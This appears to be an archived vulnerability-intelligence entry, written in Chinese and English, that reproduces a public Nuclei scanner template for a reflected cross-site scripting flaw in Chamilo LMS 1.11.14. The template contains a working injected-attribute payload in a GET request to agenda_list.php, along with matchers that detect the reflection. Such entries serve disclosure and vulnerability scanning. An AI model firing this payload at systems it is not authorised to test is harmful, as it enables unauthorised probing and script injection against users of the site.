---
title: 'chamilo-lms-xss: Chamilo LMS 1.11.14 Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: chamilo
product: Chamilo LMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/chamilo-lms-xss.yaml
biupoc_url: https://poc.biu.life/ti/a_BY9SUzQZQudvsVnXcpUM2P6t41H9VfvY0QGdZel48Nz12JkCmqVFpM770HDayukkzODPHD_7zhdTsF3WxuwcjLPasqzPRqZ7G2
references:
- https://www.invicti.com/web-applications-advisories/ns-21-001-cross-site-scripting-in-chamilo-lms
- https://seclists.org/fulldisclosure/2021/Feb/1
- https://www.exploit-db.com/exploits/50694
- https://gitbook.seguranca-informatica.pt/cve-and-exploits/cves/chamilo-lms-1.11.14-xss-vulnerabilities
- https://nvd.nist.gov/vuln/detail/CVE-2021-37391
- https://nvd.nist.gov/vuln/detail/CVE-2021-37390
- https://github.com/advisories/GHSA-fmqx-vmh5-vr5v
- https://febinj.medium.com/cve-2021-40662-chamilo-lms-1-11-14-rce-5301bad245d7
- https://scanrepeat.com/vulnerability-database/chamilo-cross-site-scripting
- https://app.opencve.io/cve/CVE-2021-37391
---

# chamilo-lms-xss: Chamilo LMS 1.11.14 Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/a_BY9SUzQZQudvsVnXcpUM2P6t41H9VfvY0QGdZel48Nz12JkCmqVFpM770HDayukkzODPHD_7zhdTsF3WxuwcjLPasqzPRqZ7G2) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Chamilo LMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Chamilo LMS 1.11.14 is vulnerable to cross-site scripting.

## PoC

```yaml
id: chamilo-lms-xss

info:
  name: Chamilo LMS 1.11.14 Cross-Site Scripting
  author: geeknik
  severity: high
  description: Chamilo LMS 1.11.14 is vulnerable to cross-site scripting.
  reference:
    - https://www.netsparker.com/web-applications-advisories/ns-21-001-cross-site-scripting-in-chamilo-lms/
    - https://support.chamilo.org/projects/chamilo-18/wiki/Security_issues#Issue-45-2021-01-21-Moderate-impact-moderate-risk-XSS-vulnerability-in-agenda
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-79,CWE-83
  metadata:
    max-request: 1
  tags: xss,chamilo,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/main/calendar/agenda_list.php?type=xss"+onmouseover=alert(document.domain)+"'

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'agenda_js.php?type=xss" onmouseover=alert(document.domain)'

      - type: status
        status:
          - 200

      - type: word
        part: header
        words:
          - "text/html"
# digest: 4b0a004830460221009359242eec3b69343e9f4d93474cf53fa5e4094ec9239fe501cf6d144a6cf370022100d125ca7b8fe6000967b74e0fce4a1dd728dbaac09529a55ac78a969f8084264e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_chamilo-lms-xss-chamilo-lms-1-11-14-cross-site-scripting.yaml`](../../pocs/2025/2025_chamilo-lms-xss-chamilo-lms-1-11-14-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/chamilo-lms-xss.yaml
- https://www.invicti.com/web-applications-advisories/ns-21-001-cross-site-scripting-in-chamilo-lms
- https://seclists.org/fulldisclosure/2021/Feb/1
- https://www.exploit-db.com/exploits/50694
- https://gitbook.seguranca-informatica.pt/cve-and-exploits/cves/chamilo-lms-1.11.14-xss-vulnerabilities
- https://nvd.nist.gov/vuln/detail/CVE-2021-37391
- https://nvd.nist.gov/vuln/detail/CVE-2021-37390
- https://github.com/advisories/GHSA-fmqx-vmh5-vr5v
- https://febinj.medium.com/cve-2021-40662-chamilo-lms-1-11-14-rce-5301bad245d7
- https://scanrepeat.com/vulnerability-database/chamilo-cross-site-scripting
- https://app.opencve.io/cve/CVE-2021-37391
